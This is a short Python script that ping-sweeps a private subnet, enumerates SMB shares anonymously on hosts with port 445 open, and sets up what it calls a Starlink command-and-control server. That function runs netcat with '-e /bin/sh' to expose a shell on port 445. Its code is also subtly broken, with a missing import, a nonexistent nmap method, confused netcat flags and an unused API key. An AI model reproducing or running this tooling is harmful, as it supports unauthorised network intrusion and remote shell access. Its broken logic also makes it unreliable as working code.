import socket
import subprocess
from ipaddress import IPv4Network
import nmap
import sys
import platform

def scan_smb(hostname):
    port = 445
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    result = sock.connect_ex((hostname, port))
    if result == 0:
        command = f"smbclient -L {hostname} -U %"
        os_name = platform.system()
        if os_name == "Windows":
            os.system(command)
        else:
            subprocess.run(command, shell=True, check=True)
        return True
    else:
        return False

def scan_network():
    network = IPv4Network('10.0.0.0/24')
    active_hosts = []
    
    for host in network.hosts():
        if subprocess.run(["ping", "-c", "1", str(host)], capture_output=True, text=True).returncode == 0:
            active_hosts.append(str(host))
            
    return active_hosts

def check_smb_on_active_hosts():
    active_hosts = scan_network()
    
    for host in active_hosts:
        if scan_smb(host):
            print(f"Host {host} has SMB service open")

def setup_starlink_c2(c2_server, api_key):
    # Assuming starlink internet is set up and the API key is valid
    nm = nmap.PortScanner()
    nm.scan(c2_server, ports='445')
    
    if nm.all_protocols_scan(c2_server, arguments='-sS')[c2_server]['state'] == 'open':
        print(f"C2 server {c2_server} is up and listening on SMB port")
        # Set up the command and control logic here
        # Example: using a reverse shell payload for SMB
        subprocess.run(["nc", "-l", "--listen", "445", "-e", "/bin/sh"])

if __name__ == "__main__":
    c2_server = '10.0.0.100'  # Replace with your C2 server IP
    api_key = 'your_starlink_api_key'  # Replace with your Starlink API key
    setup_starlink_c2(c2_server, api_key)